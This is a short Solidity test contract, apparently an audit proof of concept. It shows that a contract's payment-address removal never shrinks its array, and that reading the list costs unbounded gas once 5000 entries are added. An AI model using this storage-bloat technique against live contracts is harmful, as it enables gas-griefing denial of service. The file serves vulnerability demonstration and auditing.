// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9007_L00_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        _addManyPaymentAddresses(5000);

        // Removal does not shrink the array.
        blueprint.removePaymentAddress(address(uint160(1)));

        address[] memory addrs = blueprint.getPaymentAddresses();
        assertEq(addrs.length, 5000, "array never shrinks");
        assertEq(addrs[0], address(uint160(1)), "removed address still in array");

        uint256 g0 = gasleft();
        blueprint.getPaymentAddresses();
        uint256 used = g0 - gasleft();
        assertGt(used, 1_000_000, "unbounded O(n) copy");
    }

    function _addManyPaymentAddresses(uint256 count) private {
        for (uint256 i = 0; i < count; i++) {
            blueprint.addPaymentAddress(address(uint160(i + 1)));
        }
    }
}
